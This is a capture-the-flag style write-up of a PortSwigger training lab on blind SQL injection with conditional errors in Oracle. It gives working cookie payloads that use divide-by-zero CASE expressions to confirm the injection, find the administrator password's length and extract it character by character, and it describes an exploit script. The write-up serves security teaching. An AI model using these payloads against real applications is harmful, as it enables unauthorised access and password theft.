# Blind SQL injection with conditional errors

## Lab Information
- Vulnerability section: SQL injection
- Difficulty: Practitioner
- Lab page: https://portswigger.net/web-security/sql-injection/blind/lab-conditional-errors

## 1. Lab Objective

Exploit the blind SQL injection in the tracking cookie to determine the administrator password and authenticate as the administrator.

## 2. Vulnerability Explanation

The application uses the `TrackingId` cookie in a database query similar to:

```sql
SELECT trackingId FROM someTable WHERE trackingId = '<COOKIE-VALUE>'
```

The query result is not displayed, so ordinary blind-SQLi output is unavailable. The database error behavior provides the observable signal instead. A conditional expression can perform a division by zero when a tested condition is true and return normally when it is false. An internal-server-error response therefore represents one Boolean result, while a normal response represents the other.

The lab uses Oracle syntax. Oracle's `DUAL` table makes a scalar subquery valid, and `TO_CHAR(1/0)` supplies the deliberate error expression.

## 3. Solution Walkthrough

### Confirm the injection context

1. Work with the request that contains the `TrackingId` cookie.
2. Compare a value with an unmatched quote against a value with balanced quotes. A syntax error from the unmatched quote and a normal response from the balanced form indicate that the cookie is being interpreted inside a SQL string.
3. Test an Oracle scalar subquery. A form such as `'||(SELECT '' FROM dual)||'` is valid for Oracle, while omitting the `FROM dual` clause is not.

![Lab description](img/lab_description.png)

### Create a Boolean error oracle

Use a `CASE` expression whose true branch divides by zero:

```sql
'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
```

A true condition causes an internal-server-error response. A false condition avoids the division and returns the page normally:

```sql
'||(SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
```

This gives the rest of the attack a Boolean signal without exposing query results.

### Confirm the table and administrator account

1. Query the `users` table with a single-row restriction so the scalar expression returns at most one row:

   ```sql
   '||(SELECT username||password FROM users WHERE rownum=1)||'
   ```

2. Test whether the administrator row exists by making the error branch depend on the row returned for that username:

   ```sql
   '||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
   ```

3. An internal error indicates that the row exists. A normal response for a nonexistent username indicates that the `FROM ... WHERE` query returned no row.

### Determine the password length

Add a length condition to the administrator query:

```sql
'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator' AND LENGTH(password)>19)||'
```

Try a suitable range of length values and use the response status as the filter. The length is the boundary at which the condition changes from true to false.

![Length of password](img/length_of_password.png)

### Extract the password one character at a time

For each position, test candidate characters with `SUBSTR` and use the error response as the match indicator:

```sql
'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator' AND SUBSTR(password,1,1)='a')||'
```

Replace the position and candidate character for each request. A cluster-bomb style pair of positions and characters can automate the comparison in an authorized lab workflow. Filter the responses for the internal error and assemble the matching characters in order.

![Password query](img/brute_force_password_query.png)

![Password extraction result](img/brute_force_of_password_result.png)

An equivalent arrangement moves the character comparison into the `CASE WHEN` condition:

```sql
'||(SELECT CASE WHEN (SUBSTR(password,1,1)='a') THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

![Alternative condition placement](img/condition_different_location.png)

### Authenticate as administrator

Submit the recovered administrator password through the normal login function. The expected outcome is an administrator session.

![Expected lab completion state](img/Win.png)

## 4. Python Script

`exploit.py` accepts the authorized lab base URL, places conditional-error expressions in the `TrackingId` cookie, and extracts the password character by character from the HTTP response status. It uses the locally configured proxy and expects the session context required by the authorized lab environment.
